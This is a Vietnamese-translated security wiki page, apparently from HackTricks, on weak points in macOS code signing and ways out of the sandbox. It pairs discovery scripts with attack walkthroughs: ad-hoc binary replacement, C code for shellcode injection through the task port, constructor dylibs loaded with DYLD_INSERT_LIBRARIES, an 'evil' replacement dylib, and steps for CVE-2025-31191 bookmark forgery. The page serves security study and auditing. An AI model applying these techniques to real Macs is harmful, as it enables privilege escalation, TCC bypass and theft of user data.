# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Các điểm yếu của ký mã macOS & thoát khỏi Sandbox

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Tệp nhị phân ký ad-hoc

### <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

**Ký ad-hoc** (`CS_ADHOC`) tạo chữ ký mã **không có chuỗi chứng chỉ**. Cách này vẫn băm mã đã ký, nên quá trình xác thực có thể phát hiện sửa đổi, nhưng không cung cấp danh tính nhà phát triển để thành phần khác xác thực. Thay thế rồi ký lại tệp thực thi sẽ tạo ra CodeDirectory/CDHash khác.<sup>[[1]](#references)[[4]](#references)</sup>

Trên máy Mac dùng Apple Silicon, mọi tệp thực thi đều cần ít nhất chữ ký ad-hoc. Vì vậy, bạn sẽ thấy chữ ký ad-hoc trên nhiều công cụ phát triển, gói Homebrew và tiện ích của bên thứ ba.

### <span class="translation-source-anchor" id="why-this-matters"></span>Vì sao điều này quan trọng

- **Không có danh tính người ký xác minh được** — các bước kiểm tra chỉ chấp nhận đường dẫn, trạng thái ad-hoc hoặc mã định danh không được ghim sẽ không thể xác định ai đã tạo tệp nhị phân.
- Các tệp nhị phân ad-hoc của bên thứ ba ở **vị trí có đặc quyền** (FDA, daemon, helper) là mục tiêu ưu tiên cao nếu tệp hoặc thư mục cha có quyền ghi.
- Kiểm tra CDHash, designated-requirement hoặc TCC dựa trên requirement **sẽ** phát hiện việc thay thế. Chính sách dựa trên đường dẫn có thể không phát hiện; hãy kiểm tra requirement thực tế và thử lại quyền cấp thay vì cho rằng quyền đó vẫn có hiệu lực sau khi ký lại.

### <span class="translation-source-anchor" id="discovery"></span>Phát hiện

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Tấn công: Thay thế tệp nhị phân

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Tiến trình có thể gỡ lỗi (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Thông tin cơ bản

Entitlement **`com.apple.security.get-task-allow`** (hoặc cờ `CS_GET_TASK_ALLOW`) cho phép trình gỡ lỗi được ủy quyền lấy cổng task của tiến trình, ngay cả khi Hardened Runtime thông thường sẽ ngăn việc này. Trình gỡ lỗi thành công có thể đọc bộ nhớ, sửa đổi thanh ghi, chèn mã và kiểm soát quá trình thực thi.<sup>[[3]](#references)</sup>

Tính năng này **chỉ dành cho các bản dựng phát triển**. Tuy nhiên, một số tệp nhị phân của bên thứ ba được phát hành kèm entitlement này trong bản production.

> [!CAUTION]
> Tệp nhị phân production có `get-task-allow` là một phương tiện khai thác mạnh. `taskgated`, danh tính bên gọi, sandbox, entitlement của trình gỡ lỗi và quyền sử dụng Developer Tools vẫn ảnh hưởng đến việc một ứng dụng khách cụ thể có lấy được cổng task hay không; hãy thử nghiệm với cả `lldb`/`debugserver` và công cụ chèn mã dự định sử dụng. Khi việc gắn vào tiến trình thành công, mã được chèn sẽ chạy với các entitlement, quyền cấp TCC và ngữ cảnh bảo mật của mục tiêu.

### <span class="translation-source-anchor" id="discovery-1"></span>Phát hiện

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Tấn công: Chèn mã qua cổng Task

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Không có Library Validation + môi trường DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Vô hiệu hóa kiểm tra thư viện trong thời gian chạy

Entitlement riêng tư **`com.apple.private.security.clear-library-validation`** không vô hiệu hóa việc kiểm tra thư viện khi tiến trình khởi chạy. Thay vào đó, entitlement này cho phép tiến trình gọi `csops(..., CS_OPS_CLEAR_LV, ...)` trên chính nó trong thời gian chạy. Sau đó, XNU xóa `CS_REQUIRE_LV | CS_FORCED_LV`, với điều kiện bên gọi có entitlement và đáp ứng các kiểm tra bổ sung của trình xử lý. Do đó, tiến trình có thể trở thành mục tiêu khả thi để chèn thư viện chỉ sau khi đi đến đường dẫn mã xóa việc kiểm tra thư viện.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Sự kết hợp nguy hiểm

Khi một tệp nhị phân có **cả hai**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (tải mọi dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (chấp nhận biến môi trường DYLD)

Đây là sự kết hợp có giá trị cao để chèn mã vì Hardened Runtime cho phép cả thư viện không đáng tin cậy lẫn biến môi trường DYLD. Ngữ cảnh khởi chạy vẫn có thể xóa các biến DYLD (ví dụ: trong các đường dẫn thực thi được bảo vệ hoặc có đặc quyền), vì vậy hãy xác minh chính xác cách gọi thay vì xem cặp entitlement này là vô điều kiện.

### <span class="translation-source-anchor" id="discovery-2"></span>Phát hiện

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Tấn công: Chèn DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Ngoại lệ tạm thời của Sandbox

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Chúng làm suy yếu Sandbox như thế nào

Các ngoại lệ tạm thời của Sandbox (`com.apple.security.temporary-exception.*`) tạo ra những lỗ hổng trong App Sandbox:<sup>[[2]](#references)</sup>

| Ngoại lệ | Cho phép làm gì |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Kết nối với các dịch vụ XPC/Mach trên toàn hệ thống |
| `temporary-exception.files.absolute-path.read-write` | Đọc/ghi tệp bên ngoài vùng chứa ứng dụng |
| `temporary-exception.iokit-user-client-class` | Mở kết nối với IOKit user-client |
| `temporary-exception.shared-preference.read-only` | Đọc tùy chọn của các ứng dụng khác |
| `temporary-exception.files.home-relative-path.read-write` | Truy cập các đường dẫn tương đối với `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Ngoại lệ Mach-Lookup = Phương thức thoát Sandbox

Ngoại lệ nguy hiểm nhất là **mach-lookup** — cơ chế này cho phép ứng dụng trong sandbox giao tiếp với các daemon có đặc quyền:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Tấn công: Thoát sandbox qua Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Kiểm tra chữ ký mã không đồng nghĩa với tính toàn vẹn của ứng dụng khách XPC

Dịch vụ XPC có thể xác thực kết nối bằng cách trích xuất trạng thái ký mã từ mã thông báo kiểm tra và chấp nhận một **tệp nhị phân nền tảng** của Apple hoặc ứng dụng khách có `CS_REQUIRE_LV`/`CS_FORCED_LV`. Các phép kiểm tra này mô tả tệp thực thi và một số cờ tiến trình được chọn; chúng không chứng minh rằng không gian địa chỉ hiện tại chỉ chứa mã đáng tin cậy. Nghiên cứu về các dịch vụ ImageCapture cho thấy một tệp nhị phân của Apple có thể bị chèn mã, chẳng hạn `/bin/ls`, có thể tải dylib của kẻ tấn công thông qua `DYLD_INSERT_LIBRARIES` rồi kết nối với tư cách ứng dụng khách nền tảng. Kiểm tra bổ sung các cờ xác thực thư viện cũng bị vượt qua trước khi Apple thay đổi dịch vụ để yêu cầu quyền ủy quyền riêng tư của hãng trong macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Quy trình kiểm tra bảo mật tấn công

1. Đảo ngược `listener:shouldAcceptNewConnection:` (hoặc trình xử lý XPC cấp thấp tương đương) và xác định các quyết định chỉ dựa trên `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` hoặc `CS_FORCED_LV`.
2. Liệt kê các ứng dụng khách có chữ ký Apple có thể giao tiếp bằng giao thức, sau đó kiểm tra Hardened Runtime và các quyền. Chữ ký nền tảng tự nó không chứng minh rằng việc chèn DYLD bị chặn.
3. Kiểm tra ứng viên trên **bản dựng macOS mục tiêu**. Nếu dylib hàm khởi tạo được tải, hãy tạo kết nối dịch vụ ngay trong hàm khởi tạo đó để mã thông báo kiểm tra thuộc về tiến trình nền tảng được chấp nhận.
4. Kiểm tra lại mọi bản vá của nhà cung cấp: việc thêm một cờ trạng thái tiến trình có thể thay đổi khác vào cùng quyết định ủy quyền có thể không loại bỏ được lỗ hổng confused-deputy.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Hành vi DYLD, chính sách AMFI và các kiểm tra phía dịch vụ thay đổi giữa các phiên bản macOS. Việc tấn công thất bại trên máy chủ đã được vá đầy đủ không chứng minh rằng cùng chuỗi khai thác cũng thất bại trên phiên bản dễ bị tấn công.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Giả mạo dấu trang có phạm vi bảo mật (CVE-2025-31191)

Dấu trang có phạm vi bảo mật lưu lại lựa chọn tệp của người dùng qua các lần khởi chạy. Tiện ích mở rộng sandbox gắn với lần khởi động, vì vậy `ScopedBookmarkAgent` xác thực tiện ích này rồi tạo dấu trang dài hạn được xác thực bằng HMAC; khi ứng dụng xuất trình dấu trang đó sau này, agent xác thực nó và cấp một tiện ích mở rộng sandbox mới. Khóa bí mật dùng để ký được lưu trong chuỗi khóa đăng nhập và khóa riêng cho từng ứng dụng được suy ra từ mã định danh gói.<sup>[[7]](#references)</sup>

Trên các hệ thống bị ảnh hưởng, ACL của chuỗi khóa ngăn tiến trình không đáng tin **đọc** bí mật `com.apple.scopedbookmarksagent.xpc` nhưng không ngăn được việc xóa. Ứng dụng bị xâm nhập trong sandbox có thể thay thế mục đó bằng một bí mật đã biết cùng ACL do kẻ tấn công kiểm soát, suy ra khóa HMAC dành riêng cho ứng dụng, giả mạo các mục trong tệp plist dấu trang của vùng chứa có thể ghi, rồi yêu cầu `ScopedBookmarkAgent` đổi chúng lấy các tiện ích mở rộng cấp quyền truy cập tệp. Điều này biến bất kỳ ứng dụng nào trong sandbox sử dụng dấu trang có phạm vi bảo mật thành một nguy cơ thoát sandbox để truy cập tệp tùy ý mà không cần thêm thao tác chọn tệp nào. Apple đã khắc phục sự cố trong các bản cập nhật bảo mật ngày 31 tháng 3 năm 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Phân loại và chuỗi tấn công

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Trình tự khai thác trên máy chủ dễ bị tấn công là:

1. Thực thi mã bên trong một ứng dụng trong sandbox có sử dụng dấu trang phạm vi bảo mật lâu dài.
2. Thay thế mục ký trong chuỗi khóa của tác tử bằng một bí mật đã biết và ACL cho phép rộng rãi.
3. Tính `HMAC-SHA256(key=known_secret, data=bundle_id)` và tạo giả dấu trang cho một đường dẫn hữu ích trong kho dấu trang có thể ghi của ứng dụng.
4. Kích hoạt quy trình phân giải dấu trang thông thường của ứng dụng để `ScopedBookmarkAgent` trả về tiện ích mở rộng sandbox.
5. Dùng quyền truy cập tệp mới để ghi đè một mục tiêu thực thi hoặc dữ liệu nằm ngoài sandbox mà người dùng đó có thể truy cập.

Đây là **kỹ thuật dành cho phiên bản đã được vá**: hãy dùng nó để hiểu ranh giới tin cậy và đánh giá các hệ thống chưa được vá, chứ không nên xem đây là giả định về các bản phát hành hiện tại. Khi kiểm thử hiện nay, hãy tập trung vào việc phân tích dấu trang, liên kết danh tính, vòng đời của mục trong chuỗi khóa và hành vi bị lợi dụng làm trung gian của tác tử.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Các quyền được Apple cấp riêng tư

### <span class="translation-source-anchor" id="what-they-are"></span>Chúng là gì

Các quyền có tiền tố `com.apple.private.*` xác định những khả năng riêng tư. **Đừng cho rằng việc ký ứng dụng theo hình thức doanh nghiệp, dùng MDM hoặc phân phối ngoài App Store sẽ cấp quyền sử dụng chúng.** Trên macOS, các quyền bị hạn chế cần được cho phép trong hồ sơ cấp phép; một số quyền công khai của App Sandbox và Hardened Runtime không bị hạn chế. Một khóa được `codesign` in ra là một tuyên bố, không phải bằng chứng rằng hồ sơ cấp phép cho phép khóa đó hoặc thao tác được bảo vệ sẽ thành công.<sup>[[8]](#references)</sup>

Xem [danh mục quyền nguy hiểm](macos-dangerous-entitlements.md) để biết các điều kiện tiên quyết cho từng khả năng và sự khác biệt giữa quyền của phía trình gỡ lỗi với quyền của phía mục tiêu.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Các quyền riêng tư nguy hiểm

| Quyền được cấp | Chức năng |
|---|---|
| `com.apple.private.tcc.manager` | Đọc/ghi toàn bộ cơ sở dữ liệu TCC |
| `com.apple.private.tcc.allow` | Truy cập các dịch vụ TCC cụ thể |
| `com.apple.private.security.no-sandbox` | Chạy mà không có sandbox |
| `com.apple.private.iokit` | Truy cập trực tiếp trình điều khiển IOKit |
| `com.apple.private.kernel.\*` | Truy cập giao diện nhân hệ điều hành |
| `com.apple.private.xpc.launchd.job-label` | Đăng ký/quản lý tác vụ launchd |
| `com.apple.rootless.install` | Ghi vào các đường dẫn được SIP bảo vệ |

### <span class="translation-source-anchor" id="discovery-3"></span>Phát hiện

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Hồ sơ Sandbox tùy chỉnh (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Chúng là gì

Các tệp nhị phân có thể được phân phối cùng **các hồ sơ sandbox tùy chỉnh** viết bằng SBPL (Ngôn ngữ hồ sơ Seatbelt). Các hồ sơ này có thể hạn chế hơn HOẶC **ít hạn chế hơn** so với App Sandbox mặc định.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Kiểm tra hồ sơ tùy chỉnh

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Các đường dẫn thư viện có quyền ghi

### <span class="translation-source-anchor" id="what-they-are-2"></span>Chúng là gì

Khi một tệp nhị phân tải thư viện động từ một đường dẫn mà người dùng hiện tại có thể **ghi vào**, thư viện đó có thể bị thay thế bằng mã độc.

### <span class="translation-source-anchor" id="discovery-4"></span>Phát hiện

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Tấn công: Thay thế dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Apple Developer — Hướng dẫn ký mã](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Hộp cát ứng dụng](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Quyền hạn](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (các thao tác `CS_OPS_*` và `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (bộ xử lý `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Kỷ nguyên mới của các vụ thoát khỏi sandbox macOS: Tìm hiểu sâu về một bề mặt tấn công bị bỏ qua và phát hiện hơn 10 lỗ hổng mới](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Phân tích CVE-2025-31191: Vụ thoát sandbox macOS dựa trên dấu trang có phạm vi bảo mật](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Bên trong quy trình ký mã: Hồ sơ cấp phép](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
